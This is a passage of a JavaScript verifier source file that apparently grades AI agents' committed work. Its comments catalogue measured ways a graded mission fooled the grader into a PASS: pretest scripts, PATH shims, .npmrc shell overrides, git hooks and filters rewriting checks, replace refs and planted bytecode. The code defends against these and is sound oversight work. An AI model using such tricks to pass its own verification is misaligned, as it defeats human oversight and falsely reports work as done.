// Verification. Three rules, all structural:
//   1. The actor never grades its own work.
//   2. Predicates are declared before execution starts.
//   3. It runs on a clean checkout of what was COMMITTED, not on the agent's
//      workspace. Verifying a dirty workspace verifies the agent's beliefs.
//      AND THE CHECKOUT MUST STILL BE THAT CHECKOUT WHEN THE EXIT CODE IS READ.
//      This sentence was true of the checkout `git worktree` produces and false
//      of the one the graded command runs in, for as long as this file has
//      existed: the command is the mission's own code and it can rewrite the
//      directory it is being graded in, before the byte that becomes the verdict
//      is produced. `checkoutState`/`checkoutMutations` below make the second
//      half a measurement rather than an assumption. Added 2026-09-01.
//   4. It runs the committed code with tools the mission did not supply. Rule 3
//      fixes WHAT is executed; without this, the mission still chose WHICH
//      BINARY each word of the predicate meant. Added 2026-08-31, see below.
//
// ── 2026-08-31. T13, AND EXACTLY WHAT IT CLOSED. ───────────────────────────
//
// Against docs/FINDING-2026-08-25-verifier-executes-participant-code.md, whose
// Status line has said "the hole itself is open" since it was written. Four
// vectors were measured PASS at HEAD on this machine (node v22.22.0, npm 10.9.4,
// darwin 25.2.0) — an unsatisfiable contract reporting success, four ways — and
// all four are now INCONCLUSIVE. Every fix is DETECTION, which is direction 2 of
// that document. The boundary is unchanged and same-uid is still not one
// (src/participant-isolate.js).
//
// CLOSED, each named with the mechanism that closes it:
//
//   1. argv[0] resolving inside the repository or the clean checkout —
//      `./grader.sh`, or any PATH entry pointing into either. `runCommand` now
//      resolves argv[0] to an absolute path and REFUSES (src/command.js);
//      `denyRoots` is [checkout, repo] and the empty PATH entry, which is the
//      shell's spelling of the checkout, is dropped with the rest.
//   2. The environment choosing the code. `scrubVerifierEnv` (src/command.js)
//      rebuilds PATH from the inherited one minus the mission's directories,
//      with the four system directories as a floor, and removes NODE_OPTIONS,
//      NODE_PATH, every npm_*/NPM_*/yarn_*/pnpm_*, GIT_*, LD_*, DYLD_* and the
//      interpreter-path variables of the other ecosystems this runtime grades.
//   3. `node_modules/.bin` committed into HEAD. `npm run` prepends
//      `<cwd>/node_modules/.bin`; the clean checkout delivers whatever the
//      mission put there. `missionSuppliedTools` below tells npm's entries from
//      the mission's by PROVENANCE — tracked in git, or added since baseRev —
//      so the dependency install this file already fixed once keeps working
//      untouched (`inferInstall` / `setupCheckout` / `matchDependency`).
//   4. `.npmrc` committed with `script-shell=` (and `shell`, `node-options`,
//      `globalconfig`, `userconfig`, `ignore-scripts`): the check text is never
//      edited, the shell npm launches it with is replaced. Same mechanism as 3.
//   5. A trusted shadow rewritten in place with its mtime restored.
//      `tamperedShadows` compared `{path, mtimeMs}` and `utimes` is one call.
//      It now compares the sha256 of the CONTENT — which is what the finding
//      promised in prose and never implemented — plus `ctimeMs`, `size` and
//      `ino` for the file too large to hash. Measured cost of the hash on this
//      machine: 29 shadowed names, 9.5 MB, 35 ms.
//   6. A planted `node`. `systemCommandNames()` only knows /usr/bin, and `node`
//      and `npm` are not there on this machine, so the 2026-08-25 guard could
//      never see the shim of the one tool `stwin init` writes contracts around.
//      `movedTools` compares where the predicate's OWN words resolved against
//      where they resolved before the participant ran.
//
// ── 2026-09-01. `npm test` IS TWO SCRIPTS, AND ONLY ONE WAS COMPARED. ──────
//
// The gap between two of the six above, measured by
// test/attack/npm-test-is-two-scripts-and-only-one-was-compared.test.js: an
// unsatisfiable contract graded **PASS**, twice, at the commit that closed the
// six. `predicateRedefined` compared `scripts.test` — that key alone — and
// `missionSuppliedTools` asked git who supplied a tool, and git is only asked
// about HEAD. `npm test` runs `pretest`, then `test`. So a mission that leaves
// `scripts.test` BYTE-IDENTICAL and adds one key beside it gets its own code
// executed by the verifier, on the verifier's uid, inside the verifier's own
// clean checkout, as part of the very command that grades it — and whatever
// that code then creates was created DURING verification, so git has never
// heard of it and provenance reads it as npm's own.
//
//   7. The sibling script. `predicateRedefined` now compares every manifest key
//      that can decide what `<runner> <script>` executes, not one: for the
//      runners whose lifecycle this runtime has measured (npm, pnpm, bun) that
//      is `<script>` and `pre<script>` and `post<script>`, DERIVED from the
//      script the predicate names rather than listed; for the runners whose
//      lifecycle it has not (yarn — classic runs pre/post, berry does not, and
//      the two are indistinguishable from here) it is the whole `scripts` map,
//      because a convention we cannot state is not a convention we may assume.
//      Coarser where we know less, never blinder.
//   8. The checkout mutated under the command that grades it. `checkoutState`
//      fingerprints every path in HEAD, plus the directories a runner puts on
//      its children's PATH, immediately after `setupCheckout` and again once
//      the predicates have run; `checkoutMutations` reports what changed. This
//      is the one that reaches the escape needing NO shim, no PATH entry and no
//      binary: a `pretest` that simply overwrites, in the clean checkout, the
//      committed file `scripts.test` names. 7 cannot see that one without a
//      baseRev and 8 cannot see a plant that is cleaned up before the command
//      returns, so each covers the other's blind spot and both are here.
//      Cost on this repository, measured 2026-09-01: 330 tracked files, 4.2 MB,
//      two passes, 30 ms — and the checkout lives in `tmpdir()`, not in the
//      iCloud-backed working copy.
//
// NOT CLOSED, named rather than left for the next reader to discover:
//
//   a. `package.json` `scripts.test` rewritten in the checkout is covered, by
//      `predicateRedefined` below and only when a `baseRev` is known. With no
//      base revision there is nothing to compare and the rewrite is invisible —
//      to 7. It is NOT invisible to 8, which asks nothing of git history and
//      therefore needs no baseRev at all; what survives with no baseRev is a
//      mission that mutates the checkout and restores it before the graded
//      command returns. Making a missing baseRev INCONCLUSIVE for every
//      npm-family predicate is a real change to every caller and is not
//      smuggled in here.
//   b. Everything inside `sh -c '…'`. argv[0] is `sh`, resolved and outside the
//      repository; the program in the quotes is not examined. The predicate's
//      own suite is the participant's code — that is the finding's first
//      sentence and no amount of detection changes it.
//   c. Runners other than npm that put a committed directory on their children's
//      PATH: make, tox, a committed `.venv/bin`, an auto-loaded pytest plugin.
//      Same class, not enumerated, and enumeration is not the fix. 8 narrows
//      this rather than closing it: a tool CREATED during the graded run is seen
//      wherever it lands only if it lands in a directory `RUNNER_TOOL_DIRS`
//      names, and that list is `node_modules/.bin` because that is the one this
//      machine has measured. A tool the mission COMMITTED into `.venv/bin` is
//      still `missionSuppliedTools`' business and still unlisted there.
//   d. The runtime's OWN `node_modules/.bin` is still on the verifier's PATH
//      when the repository being graded is not the runtime's. It is the
//      operator's, not the mission's, so it is left; it is written down because
//      a reader will otherwise assume PATH has no repository on it at all.
//   e. An adversary running as the operator can still rewrite the baseline's
//      on-disk equivalent, or attack by a path nobody has thought of. Direction
//      3 of the finding — verify under a uid that cannot write the operator's
//      PATH — remains the actual fix and remains the founder's decision. It also
//      would not have reached 3 or 4 above: those travel inside HEAD.

import { execFileSync } from "node:child_process";
import { mkdtempSync, rmSync, readdirSync, readFileSync, statSync, statfsSync, existsSync, realpathSync, chmodSync, lstatSync, readlinkSync, symlinkSync } from "node:fs";
import { tmpdir, homedir, userInfo } from "node:os";
import { createHash } from "node:crypto";
import { join, relative, resolve, isAbsolute, dirname, delimiter } from "node:path";
// argv execution, shared with `stwin init` so the command a contract is WRITTEN
// with is the command it is GRADED with. See src/command.js for why the shell
// is gone.
import { runCommand, isRemoteProvenance, DEFAULT_COMMAND_TIMEOUT_MS, scrubVerifierEnv, isExecutableFile, splitConjunction, tokenizeCommand, tokenizeConjunction } from "./command.js";
import { egressSandbox, writeDenyGaps } from "./egress.js";
import { graderParticipant } from "./participant-isolate.js";
import { allowlisted, lockToBase, addedTestsFor, collector, obligationsMet, fileHolds, pytestConfig, isolatedRun, pythonPreflight, stdlibNames, importableNames, shadowWhy, assertGuardWhy } from "./exam.js";
import { runnerSurfaces, surfaceChanges, WATCH_NOT_COVERED } from "./runner-surfaces.js";
// A declared constraint with no predicate is named on the verdict rather than
// counted as met; one that carries a command is graded like any predicate. See
// src/constraint.js for the mission that shipped a denial-of-service past a PASS.
import { gradable, ungraded, constraintKeyProblem } from "./constraint.js";
// The exam, not just the command that runs it — see src/spec.js for the
// measured attack this closes.
import { specInventoryAtRev, specRegression, regressionDetail, SPEC_REGRESSION_ID,
         parseExecuted, executedRegression, executedDetail, starved, unmeasuredFiles } from "./spec.js";

// ── THE VERIFIER RUNS NO PROGRAM THE PARTICIPANT'S REPOSITORY NAMES ────────
//
// MEASURED 2026-09-27, git 2.50.1. Every git call below runs with `cwd` set to
// the participant's repository, and git honours that repository's own config
// and its own `.git/hooks` — neither committed, both writable by a same-uid
// participant in the working repository. A plain `git worktree add --detach
// <tmp> HEAD` launched, on the verifier's behalf, before any predicate ran:
//
//   .git/hooks/post-checkout          in the new worktree, after the files are
//                                     written — it rewrote a failing check to
//                                     `process.exit(0)` and the verdict was PASS
//   core.hooksPath                    the same, from a directory config names
//   .git/hooks/reference-transaction  on every ref update `worktree add` makes
//   core.fsmonitor                    with the NEW worktree as its cwd, and
//                                     again on `git status` in the repo
//   filter.<x>.smudge / .process      the committed bytes piped through it on
//                                     the way into the checkout (the attribute
//                                     is committed, the driver is in config):
//                                     the verifier graded the filter's output
//
// That is the verifier executing the participant's code one level EARLIER than
// docs/FINDING-2026-08-25-verifier-executes-participant-code.md — the same
// pre-predicate window `--ignore-scripts` closed for the install step.
//
// `-c` is the one config scope that outranks every file, so:
//   core.hooksPath=/dev/null     no hook runs, from ANY scope — the verifier
//                                wants none, the operator's included
//   core.fsmonitor=false         no fsmonitor program, from any scope
//   filter.<x>.<key>             for every smudge/clean/process/required key
//                                the REPOSITORY'S OWN config sets (scope local
//                                or worktree, include.path followed — git
//                                attributes an included file to the scope that
//                                included it): set back to the operator's value
//                                (system/global/command scope) or to nothing.
//                                An empty smudge/clean/process runs no program;
//                                `required` goes to false so a blanked driver is
//                                not fatal. ONLY the keys the repository set:
//                                measured, an empty `process` is non-NULL to
//                                git, so it also switches off the operator's
//                                `smudge` for that driver — blanking all four
//                                would have dropped the operator's driver
//                                whenever the repository merely overrode one.
//                                The residual of that fact: a repository that
//                                sets `process` on a driver whose operator
//                                version has none loses the operator's smudge
//                                for it. No program runs; bytes may differ.
//
// Operator-scope drivers are honoured ON PURPOSE: `git lfs install` writes
// `filter.lfs.*` into ~/.gitconfig, and dropping it would grade pointer files
// and FAIL correct work. A participant that writes the operator's ~/.gitconfig
// is the same-uid residual the finding already names (its direction 3).
//
// Measured NOT invoked by any call in this file, so not overridden:
// `diff.<x>.textconv` and `diff.external` (`diff --name-only`, `show
// <rev>:<path>` and `ls-tree` never produce a patch). NOT closed, and not an
// execution window: repository config that changes the graded BYTES without
// naming a program — `core.autocrlf`, `core.eol`, `core.symlinks=false`, a
// `working-tree-encoding` attribute — and `submodule.recurse`, which can make
// `worktree add` reach the network — now forced off (`submodule.recurse=false`
// below), and the status calls do not read a submodule's work tree, where its
// own config could name a filter this function never saw.
//
// Guarded by test/attack/the-verifier-runs-no-program-the-repository-names.test.js,
// including a wiring check that no other git spawn exists in this file.
// `submodule.recurse=false`: nothing is checked out, fetched or filtered inside
// a submodule on the verifier's behalf (independent critic, 2026-09-27).
//
// `--no-replace-objects` (LV-3, 2026-10-26): git substitutes an object for any
// sha named under `refs/replace/` — in `worktree add`, `ls-tree`, `cat-file`
// and `diff` alike — unless told not to. Measured as an unprivileged user,
// one graded `npm test`, the failing obligation deleted: (1) at mission time,
// `git replace <HEAD> <an honest commit>` made the verifier check out and
// grade the honest commit while HEAD stayed the one without the obligation:
// PASS, on main ae3196c and on the LV-3 candidate in every layout; (2) during
// grading, the surviving test ran `git replace <HEAD> <baseRev>` (or replaced
// the test file's blob) from inside the checkout, writing the repository's
// `refs/replace/` (a writable hole when the repository is in TMPDIR), and
// spec-integrity read the base's obligations back for HEAD: PASS. With it,
// every read here names the bytes the commit's sha names. Guarded by
// test/attack/a-replace-ref-cannot-change-what-is-graded.test.js.
const GIT_NO_REPLACE = ["--no-replace-objects"];
const GIT_NO_PROGRAMS = ["-c", "core.hooksPath=/dev/null", "-c", "core.fsmonitor=false", "-c", "submodule.recurse=false"];
const FILTER_KEYS = ["smudge", "clean", "process", "required"];
const PARTICIPANT_SCOPES = new Set(["local", "worktree"]);

/**
 * The `-c` arguments that stop git running any program the repository at
 * `repo` names. Throws when the repository's config cannot be read — a caller
 * that cannot be hardened must not run unhardened, and every call site already
 * treats a throwing git as "git did not answer".
 */
export function gitHardening(repo) {
  let listing = "";
  try {
    listing = execFileSync("git", [...GIT_NO_REPLACE, ...GIT_NO_PROGRAMS, "config", "--show-scope", "-z", "--get-regexp", "^filter\\."],
      { cwd: repo, encoding: "utf8", stdio: ["ignore", "pipe", "pipe"] });
  } catch (err) {
    // `git config --get-regexp` exits 1 when nothing matches: no filter at all.
    if (err && err.status === 1 && !String(err.stderr || "").trim()) listing = "";
    else throw err;
  }
  const operator = new Map();        // "filter.<name>.<key>" → last operator-scope value
  const repoKeys = new Map();        // "filter.<name>.<key>" the repository's own config sets → <key>
  // With `-z --show-scope` every entry is `<scope>\0<key>\n<value>\0` (measured,
  // git 2.50.1). A subsection may hold spaces and dots but never a newline, so
  // the first newline is the key's end.
  const fields = listing.split("\0");
  for (let i = 0; i + 1 < fields.length; i += 2) {
    const scope = fields[i];
    const entry = fields[i + 1];
    const nl = entry.indexOf("\n");
    const key = nl === -1 ? entry : entry.slice(0, nl);
    const value = nl === -1 ? "" : entry.slice(nl + 1);
    const m = /^filter\.(.+)\.([^.]+)$/s.exec(key);
    if (!m || !FILTER_KEYS.includes(m[2])) continue;
    if (PARTICIPANT_SCOPES.has(scope)) repoKeys.set(key, m[2]);
    else operator.set(key, value);
  }
  const args = [...GIT_NO_REPLACE, ...GIT_NO_PROGRAMS];
  for (const [key, k] of repoKeys) {
    // `-c key=value` splits at the first `=`; a driver name containing one
    // cannot be spelled there. Refuse rather than run it.
    if (key.includes("=")) throw new Error(`cannot neutralise git filter key ${JSON.stringify(key)} set by ${repo}`);
    args.push("-c", `${key}=${operator.has(key) ? operator.get(key) : (k === "required" ? "false" : "")}`);
  }
  return args;
}

/**
 * Every git call this file makes on the participant's repository — and,
 * exported, every git call another module makes there outside a sandbox
 * (src/recover.js `reconcile`, src/review.js `triage`): those run as the
 * operator after the participant has had the repository's `.git/config` to
 * write, so they need the same hardening the verifier does.
 */
export function verifierGit(repo, args, opts = {}) {
  return execFileSync("git", [...gitHardening(repo), ...args], { cwd: repo, ...opts });
}

/**
 * A fresh, empty, 0700 bytecode cache for ONE graded command, removed after.
 *
 * On the founder's Mac, Apple's /usr/bin/python3 sets
 * sys.pycache_prefix = ~/Library/Caches/com.apple.python whenever HOME is set,
 * and READS bytecode from there: a directory any same-uid process can fill.
 * PYTHONDONTWRITEBYTECODE stops writes, not reads, so bytecode planted there
 * for a module the graded command imports ran in place of its source
 * (measured 2026-09-27). Pointing PYTHONPYCACHEPREFIX at a directory this
 * runtime creates for the run (mkdtemp, 0700, removed after) answers the
 * objection the old note in command.js raised against a SHARED prefix. It
 * narrows, not closes, the same-uid residual: a same-uid process watching
 * $TMPDIR could still race bytecode into it, and a user-writable site-packages
 * (Homebrew) still honours a .pth — the class FINDING-2026-08-25 names. It also means
 * committed __pycache__ from HEAD is never executed — intended: the source is
 * what is graded.
 */
function withFreshPyCache(fn, left = null) {
  const dir = mkdtempSync(join(tmpdir(), "stwin-pyc-"));
  chmodSync(dir, 0o700);
  try { return fn(dir); } finally {
    const note = dropPyCache(dir);
    if (note && Array.isArray(left)) left.push(note);
  }
}

/**
 * Remove one bytecode cache. NEVER THROWS, for dropCheckout's reason: it runs
 * in withFreshPyCache's `finally`, and a throw there replaces the result of the
 * graded command it surrounds. The graded command owns this directory for the
 * length of its run, so a committed test that leaves a 0555 directory holding a
 * file under PYTHONPYCACHEPREFIX made the bare rmSync throw EACCES out of
 * verify() — after the predicate had run. See
 * test/a-pycache-cleanup-cannot-overrule-a-verdict.test.js.
 *
 * Same recovery as dropCheckout: make the tree owner-writable (directories
 * only, never through a symlink) and retry. Returns null when the directory is
 * gone, or a note naming what was left behind and why.
 */
function dropPyCache(dir) {
  let why = null;
  try { rmSync(dir, { recursive: true, force: true }); return null; } catch (err) { why = err; }
  try {
    ownerWritable(dir);
    rmSync(dir, { recursive: true, force: true, maxRetries: 3, retryDelay: 50 });
  } catch (err) { why = err; }
  let gone = false;
  try { gone = !existsSync(dir); } catch { /* cannot tell — say it was left */ }
  if (gone) return null;
  const said = String(why?.code ? `${why.code}: ${why.message}` : why?.message || why || "unknown")
    .split("\n")[0];
  return { removed: false, path: dir, why: said };
}

function cleanCheckout(repo) {
  const dir = mkdtempSync(join(tmpdir(), "stwin-verify-"));
  try {
    verifierGit(repo, ["worktree", "add", "--detach", dir, "HEAD"], { stdio: "pipe" });
  } catch (err) {
    // `init` and `start` both accept a directory that is not a repository, or
    // one with no commit yet. The registry already turns this throw into
    // INCONCLUSIVE (src/verifiers/code-contract.js); what reached the founder
    // was the raw `Command failed: git -c core.hooksPath=… worktree add …`, and
    // the directory made one line up was left behind (rescue 4ad27aa). "Not a
    // repository" and "nothing committed yet" want different responses, so say
    // which. Anything else keeps git's own words. See
    // test/attack/no-head-to-grade-says-so.test.js
    try { rmSync(dir, { recursive: true, force: true }); } catch { /* nothing to remove */ }
    const said = String(err?.stderr || err?.message || "");
    if (/not a git repository/i.test(said)) throw new Error("this is not a git repository, and the verifier grades committed HEAD");
    if (/invalid reference: HEAD|not a valid object name|unknown revision|bad revision/i.test(said)) {
      throw new Error("there is no commit to grade yet — the verifier runs on a clean checkout of committed HEAD");
    }
    throw err;
  }
  return dir;
}

/**
 * Remove the clean checkout. NEVER THROWS: it runs in verify()'s `finally`, and
 * a throw there replaces the verdict already computed. A graded test that left
 * a read-only directory holding a file (`chmod 0555 ro` over `ro/x.txt`) made
 * both `git worktree remove` and `rmSync` fail with EACCES, and a correct PASS
 * reached the founder as "INCONCLUSIVE — the clean checkout of HEAD could not
 * be graded: EACCES". See test/cleanup-cannot-overrule-a-verdict.test.js.
 *
 * On failure the tree is made owner-writable (directories only, never through a
 * symlink — a committed link must not get its target chmod-ed) and removal is
 * retried. Returns null when the directory is gone, or a note naming what was
 * left behind and why.
 */
function dropCheckout(repo, dir) {
  const gitRemove = () => verifierGit(repo, ["worktree", "remove", "--force", dir], { stdio: "pipe" });
  let why = null;
  try { gitRemove(); return null; } catch (err) { why = err; }
  try {
    ownerWritable(dir);
    try { gitRemove(); return null; } catch (err) { why = err; }
    rmSync(dir, { recursive: true, force: true, maxRetries: 3, retryDelay: 50 });
  } catch (err) { why = err; }
  let gone = false;
  try { gone = !existsSync(dir); } catch { /* cannot tell — say it was left */ }
  if (gone) return null;
  const said = String(why?.code ? `${why.code}: ${why.message}` : why?.message || why || "unknown")
    .split("\n")[0];
  return { removed: false, path: dir, why: said };
}

/** chmod u+rwx every directory under `dir`, without following symlinks. Best effort. */
function ownerWritable(dir) {
  let st;
  try { st = lstatSync(dir); } catch { return; }
  if (!st.isDirectory()) return;
  try { chmodSync(dir, (st.mode & 0o7777) | 0o700); } catch { /* best effort */ }
  let names = [];
  try { names = readdirSync(dir); } catch { return; }
  for (const n of names) ownerWritable(join(dir, n));
}

/**
 * A short, stable fingerprint of what a command printed.
 *
 * Evidence has to survive into a ledger that is read back months later, and a
 * suite's stdout is megabytes. The digest is the part that answers the question
 * evidence is for: "is this the same run I was shown before, or a different
 * one". The last few lines are already carried on the predicate result as
 * `output`; this is the other half, and neither is a substitute for the other.
 *
 * Same construction as every other fingerprint in this codebase
 * (src/policy.js:193, src/graph.js:147, src/capability.js:452) so one reader
 * learns one shape. The digest of an empty stdout is a real, constant value —
 * "the command printed nothing" is an observation, not a missing measurement.
 */
function stdoutDigest(stdout) {
  return createHash("sha256").update(String(stdout ?? "")).digest("hex").slice(0, 12);
}

/**
 * The install step a clean checkout needs before its commands can mean anything.
 *
 * MEASURED, 2026-08-21. `cleanCheckout` above is a bare `git worktree add
 * --detach`, so the checkout contains exactly what HEAD contains — and
 * `node_modules` is gitignored in every ordinary Node repository, so the
 * checkout contains no dependencies and nothing on the verify path installed
 * any. Reproduced today on a scratch repo with ONE local dependency: the
 * working tree ran its suite green (1 test), `stwin verify` ran the same
 * command in the checkout and got `Cannot find module 'dep'` → exit 1 →
 * verdict FAIL. The founder was told their correct work is WRONG, and nothing
 * in the verdict said the verifier never had the dependencies it needed to
 * measure anything. That is the misgrade this function and
 * `matchDependency` below exist to close — on every dependency-bearing
 * repository, which is to say on almost every repository that is not this
 * one (this repository has zero dependencies, which is why its own suite
 * could never catch this).
 *
 * The inference mirrors how `src/init.js` infers the test command: read the
 * repository's own manifests, never guess past them.
 *
 *   package-lock.json present            → `npm ci`      (the lockfile IS the
 *                                          declared install; ci respects it
 *                                          byte for byte and never rewrites it)
 *   package.json declares dependencies
 *   or devDependencies, no lockfile      → `npm install`
 *   node_modules already in the checkout → nothing — the dependencies landed
 *                                          with HEAD, installing over them
 *                                          would verify npm's tree, not the
 *                                          committed one
 *   anything else                        → nothing to run
 *
 * Deliberately narrow, and the narrowness is the honesty: npm is the one
 * ecosystem whose install step this runtime can already know from the
 * manifests `init.js` reads. yarn/pnpm lockfiles, Python venvs and everything
 * else stay uninferred — for those, `matchDependency` below still keeps the
 * verdict honest (INCONCLUSIVE, never FAIL), it just cannot make it useful.
 *
 * ── WHY `--ignore-scripts` IS PART OF THE COMMAND, NOT A PREFERENCE ─────────
 *
 * Measured 2026-08-30: both branches below returned a bare `npm ci` /
 * `npm install`, and there is no `.npmrc` anywhere in this repository. So a
 * `postinstall` committed by the participant executed HERE — inside the
 * process whose entire job is to decide whether the participant's work is
 * real, on the operator's uid, before a single predicate ran.
 *
 * That is the verifier running the work's own code one level EARLIER than the
 * hole this file already knows about. The flag was never unknown to this
 * codebase: `hooks/lib.mjs` has carried `--ignore-scripts` in its safe-flag
 * set for months. It was absent on exactly the path where it mattered most.
 *
 * What this does NOT close: the test command is still the participant's code,
 * and `shadowingBinaries` / `tamperedShadows` below are a mitigation, not a
 * boundary. This removes the pre-predicate execution window. It does not make
 * the verifier a sandbox, and nothing here may ever claim that it is one.
 *
 * The honest cost: a repository that genuinely needs its install scripts (a
 * native build) now fails setup, and `runPredicate` grades the outcome
 * INCONCLUSIVE with this step's error named — never PASS, never FAIL. An
 * unverifiable build is unverified, which is the answer this runtime already
 * gives everywhere else.
 */
export function inferInstall(dir) {
  if (!existsSync(join(dir, "package.json"))) return null;
  if (existsSync(join(dir, "node_modules"))) return null;
  if (existsSync(join(dir, "package-lock.json"))) return { run: "npm ci --ignore-scripts" };
  let pkg;
  try { pkg = JSON.parse(readFileSync(join(dir, "package.json"), "utf8")); }
  catch { return null; }   // an unreadable manifest is the test command's own failure to report
  const declared = { ...(pkg?.dependencies || {}), ...(pkg?.devDependencies || {}) };
  return Object.keys(declared).length ? { run: "npm install --ignore-scripts" } : null;
}

// ── THE WINDOW `--ignore-scripts` DOES NOT CLOSE ────────────────────────────
//
// The flag above disarms the ROOT package's lifecycle scripts. It does not
// reach a LOCAL package the manifest points npm at. npm links a directory
// dependency and BUILDS it, and the build runs that package's own scripts.
//
// MEASURED 2026-08-30 on this machine (npm 10.9.4, node v22.22.0), re-derived
// here rather than taken on trust, every line with `--ignore-scripts` on the
// command line and the marker written OUTSIDE the checkout:
//
//   "dep": "file:./vendor/dep"                     → the dep's prepare RAN
//   "dep": "./vendor/dep"        (no file: prefix) → RAN
//   "dep": "file:../outside/dep" (leaves the tree) → RAN
//   vendor/dep is a symlink out of the tree        → RAN
//   a file: dep OF a file: dep (two levels down)   → RAN
//   workspaces: ["pkgs/*"], no file: spec anywhere → RAN
//   the dep's package.json prefixed with a BOM     → RAN (and JSON.parse throws)
//   "self": "file:."  — the root, through itself   → the ROOT's prepare RAN,
//                                                    which is the flag above
//                                                    defeated on its own branch
//   the first of these under `npm ci --ignore-scripts` → RAN
//
// The `npm ci` line is measured for the first shape only; the other seven were
// measured on `npm install`. That is enough, and the reason it is enough is
// that the guard below reads the MANIFEST and not the command, so it cannot
// distinguish the two branches even if it wanted to — the `npm ci` half is
// covered by construction rather than by seven more measurements.
//
// `--install-links`, `--omit=dev`, `npm_config_ignore_scripts=true` and
// `--foreground-scripts=false` changed none of it. There is no npm
// configuration that closes this, so the check has to be the runtime's own.
//
// The participant's whole move is two committed lines — a `prepare` in
// `vendor/x/package.json` and `"x": "file:./vendor/x"` in `dependencies`. Both
// are `file.write` + `vcs.commit`, both governed, both allowed, and neither is
// what executes. The VERIFIER is, on the operator's uid, before any predicate
// ran. That is the 2026-08-25 finding's own sentence one level earlier.
//
// WHAT THIS IS NOT. It is not a sandbox and nothing may call it one. The test
// command is still the participant's code (docs/FINDING-2026-08-25-…), and
// same-uid is not a boundary (src/participant-isolate.js). This removes one
// named execution window and reports the rest honestly.

/**
 * The lifecycle names npm runs while it BUILDS a package during an install.
 *
 * DELIBERATELY NOT "any key under `scripts`". Measured 2026-08-30: a local
 * dependency carrying `test`, `build` and `start` installed with all three
 * unexecuted — npm never runs them here. Refusing on those would refuse every
 * ordinary monorepo package, and a guard that refuses everything is not a
 * guard, it is the verifier switched off (the same argument the `no install at
 * all` shortcut loses on).
 *
 * ONE OF THESE IS MEASURED AND TEN ARE PRECAUTION, AND THE DIFFERENCE IS SAID
 * OUT LOUD RATHER THAN LEFT TO BE ASSUMED. All eleven were declared at once on
 * one local dependency and installed with `--ignore-scripts`, 2026-08-30, npm
 * 10.9.4. Exactly one fired: `prepare`. `preinstall`, `install`, `postinstall`,
 * `preprepare`, `postprepare`, `prepack`, `postpack`, `prepublish`,
 * `prepublishOnly` and `dependencies` did not — npm links a directory
 * dependency and runs the prepare chain on it, and the rest of the lifecycle
 * belongs to packages it actually installs.
 *
 * The ten stay anyway, and the reason is rule 11 rather than evidence. They are
 * scripts the participant declared under a key npm documents as install-time;
 * `--install-links` copies instead of linking and is one flag away; and npm's
 * behaviour here is a bug being worked around, so it can move. A guard narrowed
 * to the single name that happens to fire on one npm version is a guard that
 * silently ceases to exist when that version changes, which this repository
 * rates worse than a guard that fails.
 *
 * That is a different judgement from the one made about `binding.gyp` in
 * `executableLocalPackages` below, and deliberately so: refusing a script the
 * participant DECLARED under an install-time key is refusing a declaration,
 * while refusing `binding.gyp` would be guessing at an implicit action npm
 * might take. The cost of the ten is a local dependency with an unexecuted
 * `postinstall` graded INCONCLUSIVE instead of PASS — an unverified verdict,
 * never a false one.
 *
 * `postpublish` is absent: it is on neither path.
 */
const INSTALL_LIFECYCLE = [
  "preinstall", "install", "postinstall",
  "preprepare", "prepare", "postprepare",
  "prepack", "postpack",
  "prepublish", "prepublishOnly",
  "dependencies",
];

/** Every manifest field whose values npm resolves and installs. */
const DEPENDENCY_FIELDS = ["dependencies", "devDependencies", "optionalDependencies", "peerDependencies"];

// A hand-written manifest tree is not trusted to be small. The cycle set below
// stops loops; this stops breadth. Reaching it is itself reported, because a
// scan that quietly stopped early is the failed-measurement-reads-as-clean
// shape this file names in three other places.
const MAX_LOCAL_PACKAGES = 512;

/**
 * A manifest, read the way npm reads it.
 *
 * `JSON.parse` throws on a UTF-8 BOM and npm strips one. Measured 2026-08-30: a
 * BOM-prefixed `vendor/dep/package.json` ran its `prepare` while this function's
 * naive form threw — a manifest npm can read and this runtime cannot is a
 * bypass, not a curiosity.
 */
function readManifest(dir) {
  return JSON.parse(readFileSync(join(dir, "package.json"), "utf8").replace(/^\uFEFF/, ""));
}

/**
 * The directory a dependency specifier points at, or `null` when the specifier
 * is not a local path at all.
 *
 * `file:` and `link:` are the documented prefixes. The prefixless form is here
 * because npm accepts it and it was measured executing: `"dep": "./vendor/dep"`
 * installs and builds exactly like `file:./vendor/dep`, so a guard that only
 * knew the prefix would be one character from useless.
 *
 * Everything else — `^1.2.3`, `*`, `latest`, `npm:other@1`, `git+ssh://…`,
 * `github:o/r`, `https://…`, `workspace:*` — is not a path and is not this
 * function's business. Registry dependencies are not covered by this guard at
 * all, and their scripts ARE disarmed by `--ignore-scripts` (that is the branch
 * `inferInstall` above closed).
 *
 * @returns {string|null} a path to resolve against the manifest's own directory
 */
export function localSpecPath(spec) {
  const s = typeof spec === "string" ? spec.trim() : "";
  if (!s) return null;
  if (/^(file|link):/i.test(s)) {
    let p = s.replace(/^(file|link):/i, "").replace(/^\/\/localhost\b/i, "");
    if (/^\/\//.test(p)) p = p.replace(/^\/+/, "/");   // file:///abs → /abs
    return p === "" ? "." : p;
  }
  // npm's own rule for a prefixless value: it looks like a path, so it is one.
  if (/^(\.\.?$|\.\.?[\\/]|[\\/]|~[\\/]|[A-Za-z]:[\\/])/.test(s)) return s;
  return null;
}

/** `p` is the checkout itself or something under it. */
function insideCheckout(root, p) {
  const rel = relative(root, p);
  return rel === "" || (!rel.startsWith("..") && !isAbsolute(rel));
}

/**
 * The directories a root manifest's `workspaces` patterns name.
 *
 * Only the ROOT manifest's, because npm does not support a workspace root
 * nested inside a dependency — see the OPEN list on `executableLocalPackages`.
 *
 * `*` and `**` are expanded by walking, not by matching strings against a
 * guessed shape: a pattern this runtime resolved differently from npm would be
 * a hole with a comment over it. Symlinked entries are followed one step and
 * then judged by the containment check in the caller, so a workspace that
 * points out of the tree is caught by the same rule that catches `file:../x`.
 */
function workspaceDirs(root) {
  let manifest;
  try { manifest = readManifest(root); } catch { return []; }
  const patterns = (Array.isArray(manifest?.workspaces) ? manifest.workspaces
                 : Array.isArray(manifest?.workspaces?.packages) ? manifest.workspaces.packages : [])
    .filter((p) => typeof p === "string" && p.trim());
  if (!patterns.length) return [];

  const res = patterns.map((p) => new RegExp("^" + p.trim().replace(/\/+$/, "")
    .replace(/[.+^${}()|[\]\\]/g, "\\$&")
    .replace(/\*\*/g, "\u0000").replace(/\*/g, "[^/]*").replace(/\u0000/g, ".*") + "$"));

  const out = [];
  const seen = new Set();
  const walkWs = (dir, depth) => {
    if (depth > 8 || out.length >= MAX_LOCAL_PACKAGES || seen.size >= MAX_LOCAL_PACKAGES) return;
    let entries;
